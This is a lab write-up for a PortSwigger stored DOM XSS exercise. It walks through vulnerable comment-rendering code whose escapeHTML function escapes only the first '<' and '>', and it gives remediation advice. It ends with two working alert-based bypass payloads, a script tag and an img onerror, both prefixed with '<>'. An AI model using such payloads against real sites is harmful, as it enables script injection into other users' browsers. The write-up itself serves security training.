---
title: "XSS DOM Stored | PortSwigger"
description: >-
  XSS DOM Stored notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS DOM Stored

### Stored DOM XSS

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-XSS-stored" %}

This lab demonstrates an DOM vulnerability stored in the blog comment feature. To resolve the lab, use this vulnerability to run the `alert()` function.

if you insert the classic `script` into the comment area:

```javascript
<script>alert(0)</script>
```

We note that the site deletes part of the comment.

<figure><img src="../../.gitbook/assets/{4BB37EC5-B761-46BD-9EC4-FD5CF0A0CB2D}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{51EBE8E6-EF84-4721-9597-2CA33135B2FD}.png" alt=""><figcaption></figcaption></figure>

The function is:

```javascript
function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();

    function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }

    function displayComments(comments) {
        let userComments = document.getElementById("user-comments");

        for (let i = 0; i < comments.length; ++i)
        {
            comment = comments[i];
            let commentSection = document.createElement("section");
            commentSection.setAttribute("class", "comment");

            let firstPElement = document.createElement("p");

            let avatarImgElement = document.createElement("img");
            avatarImgElement.setAttribute("class", "avatar");
            avatarImgElement.setAttribute("src", comment.avatar ? escapeHTML(comment.avatar) : "/resources/images/avatarDefault.svg");

            if (comment.author) {
                if (comment.website) {
                    let websiteElement = document.createElement("a");
                    websiteElement.setAttribute("id", "author");
                    websiteElement.setAttribute("href", comment.website);
                    firstPElement.appendChild(websiteElement)
                }

                let newInnerHtml = firstPElement.innerHTML + escapeHTML(comment.author)
                firstPElement.innerHTML = newInnerHtml
            }

            if (comment.date) {
                let dateObj = new Date(comment.date)
                let month = '' + (dateObj.getMonth() + 1);
                let day = '' + dateObj.getDate();
                let year = dateObj.getFullYear();

                if (month.length < 2)
                    month = '0' + month;
                if (day.length < 2)
                    day = '0' + day;

                dateStr = [day, month, year].join('-');

                let newInnerHtml = firstPElement.innerHTML + " | " + dateStr
                firstPElement.innerHTML = newInnerHtml
            }

            firstPElement.appendChild(avatarImgElement);

            commentSection.appendChild(firstPElement);

            if (comment.body) {
                let commentBodyPElement = document.createElement("p");
                commentBodyPElement.innerHTML = escapeHTML(comment.body);

                commentSection.appendChild(commentBodyPElement);
            }
            commentSection.appendChild(document.createElement("p"));

            userComments.appendChild(commentSection);
        }
    }
};
```

* The `escapeHTML(HTML)` function does not escape **that the first** occurrence of `<` and `>` (use of `replace` simple).
* As the code then uses `innerHTML` to insert values, malicious tags can remain and be interpreted by the browser.
* Screening is therefore effective only for the first game; the following occurrences remain vulnerable.

<figure><img src="../../.gitbook/assets/{EB54F97A-8555-4C2D-AF79-A18288E9D71B}.png" alt=""><figcaption></figcaption></figure>

* Use a global replacement (`replaceAll` or a global regular expression) to escape **all** occurrences of `<` and `>`.
* Avoid using `innerHTML` for unreliable data; prefer `textContent` or `createTextNode`

<figure><img src="../../.gitbook/assets/{10F31C2E-40F6-4FF7-92C3-03DC5B7275D3}.png" alt=""><figcaption></figcaption></figure>

Payloads exploitables

* Close and inject a script:

```javascript
<><script>alert(0)</script>
```

* Force an image error to trigger `onerror:`

```javascript
<><img src=0 onerror=alert(0)>
```

These payloads work because only a few characters are transformed and additional occurrences of `<`/`>` remain interpretable.

<figure><img src="../../.gitbook/assets/{E753AEC8-197D-4ABB-8F7E-CAAA0C60147E}.png" alt=""><figcaption></figcaption></figure>
